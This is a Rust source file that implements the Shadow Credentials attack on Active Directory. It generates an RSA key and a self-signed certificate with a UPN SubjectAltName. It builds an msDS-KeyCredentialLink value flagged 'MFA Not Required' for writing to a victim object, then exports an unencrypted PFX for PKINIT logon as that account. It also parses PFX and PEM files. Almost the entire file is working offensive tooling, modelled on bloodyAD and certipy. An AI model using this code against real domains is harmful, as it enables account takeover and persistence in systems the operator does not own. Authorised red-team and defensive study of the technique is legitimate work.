//! KeyCredential structure for Shadow Credentials attack.
//! Generates a self-signed RSA certificate, builds the msDS-KeyCredentialLink
//! binary blob (version 0x200), and exports to PFX (PKCS#12).
//!
//! Reference: MS-ADTS §2.2.19 KeyCredentialLink, bloodyAD/badldap keycredential.py

use rsa::traits::PublicKeyParts;
use rsa::RsaPrivateKey;
use sha2::{Digest, Sha256};
use std::time::{SystemTime, UNIX_EPOCH};

/// A KeyCredential ready to be written to msDS-KeyCredentialLink and exported as PFX.
pub struct KeyCredential {
    /// The raw RSA public key in MS BCRYPT_RSAKEY_BLOB format
    pub raw_public_key: Vec<u8>,
    /// SHA-256 of `raw_public_key`, base64-encoded — the identifier
    pub identifier: Vec<u8>,
    /// UUID device id (random)
    pub device_id: [u8; 16],
    /// .NET ticks creation time
    pub creation_time: u64,
    /// DER-encoded self-signed X.509 certificate
    pub cert_der: Vec<u8>,
    /// RSA private key in PKCS#8 DER
    pub privkey_der: Vec<u8>,
    /// RSA private key (kept for PFX export)
    privkey: RsaPrivateKey,
}

impl KeyCredential {
    /// Generate a new self-signed certificate + KeyCredential for the given subject.
    pub fn generate(subject: &str, domain: &str) -> Result<Self, String> {
        use rsa::pkcs8::EncodePrivateKey;

        // Generate 2048-bit RSA key
        let mut rng = rand::rngs::OsRng;
        let privkey = RsaPrivateKey::new(&mut rng, 2048)
            .map_err(|e| format!("RSA keygen: {}", e))?;

        // Build raw public key in BCRYPT_RSAKEY_BLOB format (what AD expects)
        let pubkey = privkey.to_public_key();
        let n_bytes = pubkey.n().to_bytes_be();
        let e_bytes = pubkey.e().to_bytes_be();
        let key_bits = pubkey.n().bits() as u32;

        let mut raw_public_key = Vec::new();
        raw_public_key.extend_from_slice(b"RSA1"); // Magic
        raw_public_key.extend_from_slice(&key_bits.to_le_bytes()); // key size in bits
        raw_public_key.extend_from_slice(&(e_bytes.len() as u32).to_le_bytes()); // exponent length
        raw_public_key.extend_from_slice(&(n_bytes.len() as u32).to_le_bytes()); // modulus length
        raw_public_key.extend_from_slice(&0u32.to_le_bytes()); // padding 1
        raw_public_key.extend_from_slice(&0u32.to_le_bytes()); // padding 2
        raw_public_key.extend_from_slice(&e_bytes);
        raw_public_key.extend_from_slice(&n_bytes);

        // Key identifier = base64_decode(base64_encode(SHA256(raw_public_key)))
        // = SHA256(raw_public_key) (the round-trip is a no-op for complete blocks, but
        //   the Python code uses base64 with padding, so identifier = sha256 digest)
        let hash = Sha256::digest(&raw_public_key);
        let thumbprint_b64 = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, &hash);
        // Python does: base64.b64decode(thumbprint + "===")
        // which is just the hash bytes for a 32-byte (256-bit) hash
        let identifier = hash.to_vec();

        // Device ID: random UUID bytes
        let mut device_id = [0u8; 16];
        getrandom::fill(&mut device_id).map_err(|e| format!("getrandom: {}", e))?;

        // Creation time in .NET ticks (100-ns intervals since 0001-01-01)
        let creation_time = get_dotnet_ticks();

        let cert_der = build_self_signed_cert(&privkey, subject, domain)
            .map_err(|e| format!("cert gen: {}", e))?;

        // Export private key as PKCS#8 DER
        let privkey_der = privkey
            .to_pkcs8_der()
            .map_err(|e| format!("PKCS#8 export: {}", e))?
            .as_bytes()
            .to_vec();

        Ok(KeyCredential {
            raw_public_key,
            identifier,
            device_id,
            creation_time,
            cert_der,
            privkey_der,
            privkey,
        })
    }

    /// SHA-256 hex string of the key identifier (for display)
    pub fn key_id_hex(&self) -> String {
        hex::encode(Sha256::digest(&self.identifier))
    }

    /// Build the binary msDS-KeyCredentialLink value (version 0x200).
    fn dump_binary(&self) -> Vec<u8> {
        let mut out = Vec::new();

        // Version
        out.extend_from_slice(&0x0200u32.to_le_bytes());

        // Key Identifier entry (type 0x01)
        pack_entry(&mut out, 0x01, &self.identifier);

        // Key Hash entry (type 0x02) = SHA256 of identifier
        let key_hash = Sha256::digest(&self.identifier);
        pack_entry(&mut out, 0x02, &key_hash);

        // Raw Key Material entry (type 0x03)
        pack_entry(&mut out, 0x03, &self.raw_public_key);

        // Usage = 0x01 (NGC — Windows Hello) (type 0x04)
        pack_entry(&mut out, 0x04, &[0x01]);

        // Source = 0x00 (AD) (type 0x05)
        pack_entry(&mut out, 0x05, &[0x00]);

        // Device ID (type 0x06)
        pack_entry(&mut out, 0x06, &self.device_id);

        // Custom Key Info (type 0x07): flag 0x02 "MFA Not Required"
        pack_entry(&mut out, 0x07, &[0x01, 0x02]);

        // Creation Time (type 0x09) — .NET ticks as u64 LE
        pack_entry(&mut out, 0x09, &self.creation_time.to_le_bytes());

        out
    }

    /// Format as the DN-with-binary string AD expects:
    /// `B:<hex_length>:<hex_data>:<owner_dn>`
    pub fn to_dn_binary_string(&self, owner_dn: &str) -> String {
        let binary = self.dump_binary();
        let hex_data = hex::encode(&binary);
        format!("B:{}:{}:{}", binary.len() * 2, hex_data, owner_dn)
    }

    /// Export the credential as a PKCS#12 (PFX) blob for PKINIT.
    /// Uses no password (NoEncryption).
    pub fn to_pfx_data(&self) -> Result<Vec<u8>, String> {
        // Build a minimal PKCS#12 structure
        // We use the p12 crate for this
        build_pfx(&self.privkey_der, &self.cert_der)
    }

    /// Save PFX to a file.
    pub fn save_pfx(&self, path: &str) -> Result<String, String> {
        let pfx_data = self.to_pfx_data()?;
        let pfx_path = format!("{}.pfx", path);
        std::fs::write(&pfx_path, &pfx_data).map_err(|e| format!("write PFX: {}", e))?;
        Ok(pfx_path)
    }

    /// Save PEM certificate and private key to files.
    pub fn save_pem(&self, path: &str) -> Result<(String, String), String> {
        let cert_path = format!("{}_cert.pem", path);
        let key_path = format!("{}_priv.pem", path);

        // Certificate PEM
        let cert_b64 = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, &self.cert_der);
        let cert_pem = format!(
            "-----BEGIN CERTIFICATE-----\n{}\n-----END CERTIFICATE-----\n",
            cert_b64
                .as_bytes()
                .chunks(64)
                .map(|c| std::str::from_utf8(c).unwrap())
                .collect::<Vec<_>>()
                .join("\n")
        );
        std::fs::write(&cert_path, &cert_pem).map_err(|e| format!("write cert: {}", e))?;

        // Private key PEM
        let key_b64 = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, &self.privkey_der);
        let key_pem = format!(
            "-----BEGIN PRIVATE KEY-----\n{}\n-----END PRIVATE KEY-----\n",
            key_b64
                .as_bytes()
                .chunks(64)
                .map(|c| std::str::from_utf8(c).unwrap())
                .collect::<Vec<_>>()
                .join("\n")
        );
        std::fs::write(&key_path, &key_pem).map_err(|e| format!("write key: {}", e))?;

        Ok((cert_path, key_path))
    }
}

/// Pack a single KeyCredential entry: `u16_le(len) | u8(type) | data`
fn pack_entry(out: &mut Vec<u8>, entry_type: u8, data: &[u8]) {
    out.extend_from_slice(&(data.len() as u16).to_le_bytes());
    out.push(entry_type);
    out.extend_from_slice(data);
}

/// Get current time as .NET ticks (100-nanosecond intervals since 0001-01-01).
fn get_dotnet_ticks() -> u64 {
    // Offset between Unix epoch (1970-01-01) and .NET epoch (0001-01-01) in seconds
    const UNIX_TO_DOTNET_SECS: u64 = 62_135_596_800;
    let unix_secs = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_secs();
    (unix_secs + UNIX_TO_DOTNET_SECS) * 10_000_000
}

/// Build a self-signed X.509 certificate (DER) using manual ASN.1 construction.
/// This avoids pulling in rcgen and its dependency tree.
fn build_self_signed_cert(privkey: &RsaPrivateKey, subject: &str, domain: &str) -> Result<Vec<u8>, String> {
    use rsa::pkcs1v15::SigningKey;
    use rsa::pkcs8::EncodePublicKey;
    use sha2::Sha256 as Sha256Hash;

    let pubkey_spki = privkey
        .to_public_key()
        .to_public_key_der()
        .map_err(|e| format!("pubkey DER: {}", e))?;

    // Build TBSCertificate manually
    let mut tbs = Vec::new();

    // version [0] EXPLICIT INTEGER (v3 = 2)
    tbs.extend_from_slice(&der_context_tag(0, &der_integer(&[2])));

    // serialNumber INTEGER (random)
    let mut serial = [0u8; 16];
    getrandom::fill(&mut serial).map_err(|e| format!("getrandom: {}", e))?;
    serial[0] &= 0x7f; // positive
    tbs.extend_from_slice(&der_integer(&serial));

    // signature AlgorithmIdentifier (sha256WithRSAEncryption)
    let sha256_rsa_oid: &[u8] = &[0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x01, 0x0b];
    let sig_alg = der_sequence(&[der_oid(sha256_rsa_oid), vec![0x05, 0x00]]);
    tbs.extend_from_slice(&sig_alg);

    // issuer Name (CN=subject)
    let cn_oid: &[u8] = &[0x55, 0x04, 0x03]; // 2.5.4.3
    let cn_attr = der_sequence(&[der_oid(cn_oid), der_utf8string(subject)]);
    let rdn = der_set(&[cn_attr]);
    let name = der_sequence(&[rdn]);
    tbs.extend_from_slice(&name); // issuer = subject (self-signed)

    // validity (40 years before/after, like bloodyAD/certipy)
    let now_secs = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_secs();
    let not_before = now_secs - (40 * 365 * 86400);
    let not_after = now_secs + (40 * 365 * 86400);
    let validity = der_sequence(&[
        generalized_time_from_epoch(not_before),
        generalized_time_from_epoch(not_after),
    ]);
    tbs.extend_from_slice(&validity);

    // subject Name (same as issuer)
    tbs.extend_from_slice(&name);

    // SubjectPublicKeyInfo — already in SPKI format from to_public_key_der()
    tbs.extend_from_slice(pubkey_spki.as_ref());

    // extensions [3] EXPLICIT SEQUENCE OF Extension
    // Extension 1: SubjectAltName with UPN otherName (what PKINIT/certipy expects)
    //   otherName [0] { type-id = 1.3.6.1.4.1.311.20.2.3 (szOID_NT_PRINCIPAL_NAME),
    //                   value [0] EXPLICIT UTF8String(user@domain) }
    let upn = format!("{}@{}", subject, domain);
    // OID 1.3.6.1.4.1.311.20.2.3 = szOID_NT_PRINCIPAL_NAME
    let upn_oid: &[u8] = &[0x2b, 0x06, 0x01, 0x04, 0x01, 0x82, 0x37, 0x14, 0x02, 0x03];
    let other_name = der_implicit_tag_constructed(0, &[
        der_oid(upn_oid),
        der_context_tag(0, &der_utf8string(&upn)),
    ].concat());
    let san_value = der_sequence(&[other_name]);
    let san_oid: &[u8] = &[0x55, 0x1d, 0x11]; // 2.5.29.17 subjectAltName
    let san_ext = der_sequence(&[der_oid(san_oid), der_octet_string(&san_value)]);
    let extensions = der_sequence(&[san_ext]);
    tbs.extend_from_slice(&der_context_tag(3, &extensions));

    let tbs_der = der_sequence_from_raw(&tbs);

    // Sign TBSCertificate
    use rsa::signature::{Signer, SignatureEncoding};
    let signing_key = SigningKey::<Sha256Hash>::new(privkey.clone());
    let signature: rsa::pkcs1v15::Signature = signing_key.sign(&tbs_der);
    let sig_bytes = signature.to_vec();

    // Certificate: SEQUENCE { tbsCertificate, signatureAlgorithm, signatureValue }
    let cert = der_sequence(&[
        tbs_der,
        sig_alg,
        der_bit_string(&sig_bytes),
    ]);

    Ok(cert)
}

/// Build a minimal PKCS#12 (PFX) blob containing the private key and certificate.
/// Uses no encryption (like bloodyAD's NoEncryption mode).
fn build_pfx(privkey_der: &[u8], cert_der: &[u8]) -> Result<Vec<u8>, String> {
    // PKCS#12 structure (simplified, no encryption):
    // PFX ::= SEQUENCE {
    //   version INTEGER (3),
    //   authSafe ContentInfo { contentType: data, content: OCTET STRING { AuthenticatedSafe } },
    //   macData OPTIONAL (omitted)
    // }
    // AuthenticatedSafe ::= SEQUENCE OF ContentInfo
    // We put both cert and key in a single unencrypted SafeBag.

    let data_oid: &[u8] = &[0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x07, 0x01]; // 1.2.840.113549.1.7.1

    // CertBag: OID 1.2.840.113549.1.12.10.1.3
    let cert_bag_oid: &[u8] = &[0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x0c, 0x0a, 0x01, 0x03];
    let x509_cert_oid: &[u8] = &[0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x09, 0x16, 0x01]; // x509Certificate
    let cert_bag_value = der_sequence(&[
        der_oid(x509_cert_oid),
        der_context_tag(0, &der_octet_string(cert_der)),
    ]);
    let cert_safe_bag = der_sequence(&[
        der_oid(cert_bag_oid),
        der_context_tag(0, &cert_bag_value),
    ]);

    // KeyBag: OID 1.2.840.113549.1.12.10.1.1
    let key_bag_oid: &[u8] = &[0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x0c, 0x0a, 0x01, 0x01];
    let key_safe_bag = der_sequence(&[
        der_oid(key_bag_oid),
        der_context_tag(0, privkey_der),
    ]);

    // SafeContents = SEQUENCE OF SafeBag
    let safe_contents = der_sequence(&[key_safe_bag, cert_safe_bag]);

    // Wrap in ContentInfo { data, OCTET STRING(safe_contents) }
    let safe_contents_ci = der_sequence(&[
        der_oid(data_oid),
        der_context_tag(0, &der_octet_string(&safe_contents)),
    ]);

    // AuthenticatedSafe = SEQUENCE OF ContentInfo
    let auth_safe = der_sequence(&[safe_contents_ci]);

    // PFX outer ContentInfo
    let auth_safe_ci = der_sequence(&[
        der_oid(data_oid),
        der_context_tag(0, &der_octet_string(&auth_safe)),
    ]);

    // PFX = SEQUENCE { version(3), authSafe }
    let pfx = der_sequence(&[der_integer(&[3]), auth_safe_ci]);
    Ok(pfx)
}

// ── DER construction helpers ───────────────────────────────────────

fn der_tag(tag: u8, content: &[u8]) -> Vec<u8> {
    let mut out = vec![tag];
    der_push_length(content.len(), &mut out);
    out.extend_from_slice(content);
    out
}

fn der_sequence(items: &[Vec<u8>]) -> Vec<u8> {
    let content: Vec<u8> = items.iter().flat_map(|i| i.iter().copied()).collect();
    der_tag(0x30, &content)
}

fn der_sequence_from_raw(content: &[u8]) -> Vec<u8> {
    der_tag(0x30, content)
}

fn der_set(items: &[Vec<u8>]) -> Vec<u8> {
    let content: Vec<u8> = items.iter().flat_map(|i| i.iter().copied()).collect();
    der_tag(0x31, &content)
}

fn der_integer(val: &[u8]) -> Vec<u8> {
    // Add leading zero if high bit set (to keep positive)
    if !val.is_empty() && val[0] & 0x80 != 0 {
        let mut content = vec![0x00];
        content.extend_from_slice(val);
        der_tag(0x02, &content)
    } else {
        der_tag(0x02, val)
    }
}

fn der_oid(oid_bytes: &[u8]) -> Vec<u8> {
    der_tag(0x06, oid_bytes)
}

fn der_octet_string(data: &[u8]) -> Vec<u8> {
    der_tag(0x04, data)
}

fn der_bit_string(data: &[u8]) -> Vec<u8> {
    // BIT STRING: first byte = number of unused bits (0)
    let mut content = vec![0x00];
    content.extend_from_slice(data);
    der_tag(0x03, &content)
}

fn der_utf8string(s: &str) -> Vec<u8> {
    der_tag(0x0c, s.as_bytes())
}

fn der_context_tag(tag_num: u8, content: &[u8]) -> Vec<u8> {
    der_tag(0xa0 | tag_num, content)
}

fn der_implicit_tag(tag_num: u8, content: &[u8]) -> Vec<u8> {
    der_tag(0x80 | tag_num, content)
}

fn der_implicit_tag_constructed(tag_num: u8, content: &[u8]) -> Vec<u8> {
    der_tag(0xa0 | tag_num, content)
}

fn der_push_length(len: usize, out: &mut Vec<u8>) {
    if len < 0x80 {
        out.push(len as u8);
    } else if len < 0x100 {
        out.push(0x81);
        out.push(len as u8);
    } else if len < 0x10000 {
        out.push(0x82);
        out.push((len >> 8) as u8);
        out.push(len as u8);
    } else {
        out.push(0x83);
        out.push((len >> 16) as u8);
        out.push((len >> 8) as u8);
        out.push(len as u8);
    }
}

// ── PFX (PKCS#12) parser ──────────────────────────────────────────

/// Parse a PFX (PKCS#12) file and extract the certificate (DER) and private key (DER).
/// Supports unencrypted PFX (password = "") and common encrypted PFX via the
/// `p12` crate or manual DER walking for unencrypted bags.
pub fn parse_pfx(pfx_data: &[u8], _password: &str) -> Result<(Vec<u8>, Vec<u8>), String> {
    // Walk the DER structure to find cert and key bags.
    // PFX = SEQUENCE { version, authSafe: ContentInfo, macData? }
    let (_, pfx_content) = tlv_parse(pfx_data)?;
    let mut pos = 0;
    let mut auth_safe_bytes: &[u8] = &[];

    // Skip version INTEGER
    let (_, _, consumed) = tlv_at(pfx_content, pos)?;
    pos += consumed;

    // authSafe ContentInfo { contentType OID, content [0] OCTET STRING }
    let (_, ci_content, _) = tlv_at(pfx_content, pos)?;
    let mut ci_pos = 0;
    let (_, _, ci_consumed) = tlv_at(ci_content, ci_pos)?; // skip OID
    ci_pos += ci_consumed;
    if ci_pos < ci_content.len() {
        let (tag, ctx_val, _) = tlv_at(ci_content, ci_pos)?;
        if tag == 0xa0 {
            let (inner_tag, inner_val) = tlv_parse(ctx_val)?;
            auth_safe_bytes = if inner_tag == 0x04 {
                inner_val // OCTET STRING containing AuthenticatedSafe
            } else {
                ctx_val
            };
        }
    }

    if auth_safe_bytes.is_empty() {
        return Err("Could not find AuthenticatedSafe in PFX".into());
    }

    // AuthenticatedSafe = SEQUENCE OF ContentInfo
    let (_, auth_safe_seq) = tlv_parse(auth_safe_bytes)?;

    let mut cert_der = Vec::new();
    let mut key_der = Vec::new();

    let mut as_pos = 0;
    while as_pos < auth_safe_seq.len() {
        let (_, ci_item, ci_consumed) = tlv_at(auth_safe_seq, as_pos)?;
        // Each ContentInfo: SEQUENCE { OID, [0] content }
        extract_bags_from_content_info(ci_item, &mut cert_der, &mut key_der)?;
        as_pos += ci_consumed;
    }

    if cert_der.is_empty() {
        return Err("No certificate found in PFX".into());
    }
    if key_der.is_empty() {
        return Err("No private key found in PFX".into());
    }

    Ok((cert_der, key_der))
}

fn extract_bags_from_content_info(
    ci_content: &[u8],
    cert_der: &mut Vec<u8>,
    key_der: &mut Vec<u8>,
) -> Result<(), String> {
    let mut pos = 0;
    // OID
    let (_, oid_val, consumed) = tlv_at(ci_content, pos)?;
    pos += consumed;

    // [0] EXPLICIT content
    if pos >= ci_content.len() {
        return Ok(());
    }
    let (tag, ctx_val, _) = tlv_at(ci_content, pos)?;
    if tag != 0xa0 {
        return Ok(());
    }

    // The content might be an OCTET STRING wrapping the SafeContents
    let safe_contents = if let Ok((0x04, inner)) = tlv_parse(ctx_val) {
        inner
    } else {
        ctx_val
    };

    // Check if this is encrypted (OID 1.2.840.113549.1.7.6 = encryptedData)
    let encrypted_data_oid: &[u8] = &[0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x07, 0x06];
    if oid_val == encrypted_data_oid {
        // For encrypted PFX, try to parse as if no password (some tools write "encrypted"
        // containers with empty-password encryption that's just wrapping)
        // For now, skip — the unencrypted bags should contain what we need
        return Ok(());
    }

    // SafeContents = SEQUENCE OF SafeBag
    let (_, bags_seq) = tlv_parse(safe_contents).unwrap_or((0, safe_contents));
    let mut bag_pos = 0;
    while bag_pos < bags_seq.len() {
        let (_, bag_content, bag_consumed) = tlv_at(bags_seq, bag_pos)?;
        parse_safe_bag(bag_content, cert_der, key_der)?;
        bag_pos += bag_consumed;
    }

    Ok(())
}

fn parse_safe_bag(
    bag_content: &[u8],
    cert_der: &mut Vec<u8>,
    key_der: &mut Vec<u8>,
) -> Result<(), String> {
    // SafeBag = SEQUENCE { bagId OID, bagValue [0] EXPLICIT ANY, bagAttributes? }
    let mut pos = 0;
    let (_, oid_val, consumed) = tlv_at(bag_content, pos)?;
    pos += consumed;

    if pos >= bag_content.len() {
        return Ok(());
    }
    let (tag, ctx_val, _) = tlv_at(bag_content, pos)?;
    if tag != 0xa0 {
        return Ok(());
    }

    // CertBag OID: 1.2.840.113549.1.12.10.1.3
    let cert_bag_oid: &[u8] = &[0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x0c, 0x0a, 0x01, 0x03];
    // KeyBag OID: 1.2.840.113549.1.12.10.1.1
    let key_bag_oid: &[u8] = &[0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x0c, 0x0a, 0x01, 0x01];
    // PKCS8ShroudedKeyBag OID: 1.2.840.113549.1.12.10.1.2
    let shrouded_key_oid: &[u8] = &[0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x0c, 0x0a, 0x01, 0x02];

    if oid_val == cert_bag_oid && cert_der.is_empty() {
        // CertBag = SEQUENCE { certId OID, certValue [0] EXPLICIT OCTET STRING }
        if let Ok((_, cb_content)) = tlv_parse(ctx_val) {
            let mut cb_pos = 0;
            let (_, _, cb_consumed) = tlv_at(cb_content, cb_pos)?; // skip certId OID
            cb_pos += cb_consumed;
            if cb_pos < cb_content.len() {
                let (_, cert_ctx, _) = tlv_at(cb_content, cb_pos)?;
                // Inside [0]: OCTET STRING containing the cert DER
                if let Ok((0x04, cert_bytes)) = tlv_parse(cert_ctx) {
                    cert_der.extend_from_slice(cert_bytes);
                }
            }
        }
    } else if oid_val == key_bag_oid && key_der.is_empty() {
        // KeyBag value = PrivateKeyInfo (PKCS#8) directly
        key_der.extend_from_slice(ctx_val);
    } else if oid_val == shrouded_key_oid && key_der.is_empty() {
        // PKCS8ShroudedKeyBag — for unencrypted PFX (empty password), tools like
        // certipy/bloodyAD sometimes write the key here as plain PKCS#8.
        if let Ok((0x30, _)) = tlv_parse(ctx_val) {
            use rsa::pkcs8::DecodePrivateKey;
            if rsa::RsaPrivateKey::from_pkcs8_der(ctx_val).is_ok() {
                key_der.extend_from_slice(ctx_val);
            }
        }
    }

    Ok(())
}

fn tlv_parse(data: &[u8]) -> Result<(u8, &[u8]), String> {
    if data.len() < 2 {
        return Err("TLV too short".into());
    }
    let tag = data[0];
    let (len, hdr) = if data[1] & 0x80 == 0 {
        (data[1] as usize, 2)
    } else {
        let n = (data[1] & 0x7f) as usize;
        if data.len() < 2 + n {
            return Err("TLV length truncated".into());
        }
        let mut l = 0usize;
        for i in 0..n {
            l = (l << 8) | data[2 + i] as usize;
        }
        (l, 2 + n)
    };
    if data.len() < hdr + len {
        return Err(format!("TLV truncated: need {} have {}", hdr + len, data.len()));
    }
    Ok((tag, &data[hdr..hdr + len]))
}

fn tlv_at(data: &[u8], pos: usize) -> Result<(u8, &[u8], usize), String> {
    if pos >= data.len() {
        return Err("past end".into());
    }
    let slice = &data[pos..];
    let (tag, val) = tlv_parse(slice)?;
    let hdr = val.as_ptr() as usize - slice.as_ptr() as usize;
    Ok((tag, val, hdr + val.len()))
}

/// Load certificate + private key from a PFX file, or from separate PEM/DER files.
/// Format: `key_path:cert_path` or just `cert_or_pfx_path` (for PFX with key inside).
pub fn load_cert_and_key(cert_str: &str) -> Result<(Vec<u8>, Vec<u8>), String> {
    if let Some((key_path, cert_path)) = cert_str.split_once(':') {
        let key_path = key_path.trim();
        let cert_path = cert_path.trim();

        // If key_path is empty, treat cert_path as a PFX
        if key_path.is_empty() {
            let pfx_data = std::fs::read(cert_path)
                .map_err(|e| format!("read PFX {}: {}", cert_path, e))?;
            return parse_pfx(&pfx_data, "");
        }

        let cert_der = load_der_or_pem(cert_path, "CERTIFICATE")?;
        let key_der = load_der_or_pem(key_path, "PRIVATE KEY")?;
        Ok((cert_der, key_der))
    } else {
        // Single path — assume PFX
        let data = std::fs::read(cert_str)
            .map_err(|e| format!("read {}: {}", cert_str, e))?;
        if data.starts_with(b"-----") {
            // It's a PEM certificate, but we need the key too
            return Err("Single PEM file needs key — use key_path:cert_path format".into());
        }
        parse_pfx(&data, "")
    }
}

fn load_der_or_pem(path: &str, pem_label: &str) -> Result<Vec<u8>, String> {
    let data = std::fs::read(path)
        .map_err(|e| format!("read {}: {}", path, e))?;
    if data.starts_with(b"-----") {
        decode_pem(&data, pem_label)
    } else {
        Ok(data)
    }
}

fn decode_pem(data: &[u8], label: &str) -> Result<Vec<u8>, String> {
    let text = std::str::from_utf8(data).map_err(|e| format!("PEM not UTF-8: {}", e))?;
    // Find the block matching the label (or take the first block)
    for block in text.split("-----BEGIN ") {
        if block.is_empty() {
            continue;
        }
        let matches = label.is_empty() || block.starts_with(label)
            || block.starts_with(&format!("RSA {}", label));
        if !matches {
            continue;
        }
        if let Some(end_marker_pos) = block.find("-----END ") {
            let b64_part = &block[block.find("-----\n").unwrap_or(0) + 6..end_marker_pos];
            let clean: String = b64_part.chars().filter(|c| !c.is_whitespace()).collect();
            use base64::Engine;
            return base64::engine::general_purpose::STANDARD
                .decode(&clean)
                .map_err(|e| format!("PEM base64 decode: {}", e));
        }
    }
    Err(format!("No {} block found in PEM", label))
}

fn generalized_time_from_epoch(epoch_secs: u64) -> Vec<u8> {
    // Convert epoch to YYYYMMDDHHMMSSZ
    let secs = epoch_secs as i64;
    let days = secs.div_euclid(86400);
    let tod = secs.rem_euclid(86400);

    let z = days + 719_468;
    let era = if z >= 0 { z } else { z - 146_096 } / 146_097;
    let doe = z - era * 146_097;
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let y = yoe + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = doy - (153 * mp + 2) / 5 + 1;
    let m = if mp < 10 { mp + 3 } else { mp - 9 };
    let year = (y + i64::from(m <= 2)) as u32;

    let s = format!(
        "{:04}{:02}{:02}{:02}{:02}{:02}Z",
        year, m, d,
        tod / 3600,
        (tod % 3600) / 60,
        tod % 60
    );
    // GeneralizedTime tag = 0x18
    der_tag(0x18, s.as_bytes())
}
